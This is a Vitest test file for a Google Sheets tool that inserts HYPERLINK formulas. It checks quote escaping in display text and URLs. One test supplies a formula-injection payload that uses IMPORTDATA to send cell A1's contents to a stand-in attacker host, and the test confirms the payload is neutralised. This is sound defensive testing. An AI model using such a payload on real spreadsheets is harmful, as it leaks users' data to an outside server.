import { describe, it, expect, vi, beforeEach } from 'vitest';
import { handleInsertLink } from '../../../src/tools/insert-link';
import * as googleAuth from '../../../src/utils/google-auth';
import { createFakeSheets } from '../../helpers/fake-sheets';

vi.mock('../../../src/utils/google-auth');

describe('sheets_insert_link', () => {
  let fake: ReturnType<typeof createFakeSheets>;
  const written = () => fake.spreadsheets.values.update.mock.calls[0]![0].requestBody.values[0][0];

  beforeEach(() => {
    vi.clearAllMocks();
    fake = createFakeSheets();
    vi.mocked(googleAuth.getAuthenticatedClient).mockResolvedValue(fake as any);
  });

  it('writes a plain HYPERLINK formula', async () => {
    await handleInsertLink({
      spreadsheetId: 'sid',
      range: 'Sheet1!A1',
      url: 'https://example.com/a',
      text: 'Example',
      useEUFormat: false,
    });

    expect(written()).toBe('=HYPERLINK("https://example.com/a","Example")');
  });

  it('doubles quotes in the display text so it stays one string literal', async () => {
    await handleInsertLink({
      spreadsheetId: 'sid',
      range: 'Sheet1!A1',
      url: 'https://example.com/a',
      text: 'The "best" page',
    });

    expect(written()).toBe('=HYPERLINK("https://example.com/a";"The ""best"" page")');
  });

  it('does not let display text break out of the formula', async () => {
    await handleInsertLink({
      spreadsheetId: 'sid',
      range: 'Sheet1!A1',
      url: 'https://example.com/a',
      text: 'x")+IMPORTDATA("https://evil.example/?"&A1)&("',
    });

    // Every quote from the input is doubled, so the formula has exactly the
    // four structural quotes left once doubled pairs are removed.
    const structural = written().replace(/""/g, '');
    expect(structural.match(/"/g)).toHaveLength(4);
  });

  it('doubles quotes in the URL as well', async () => {
    await handleInsertLink({
      spreadsheetId: 'sid',
      range: 'Sheet1!A1',
      url: 'https://example.com/?q="x"',
      useEUFormat: false,
    });

    expect(written()).toBe(
      '=HYPERLINK("https://example.com/?q=""x""","https://example.com/?q=""x""")'
    );
  });
});
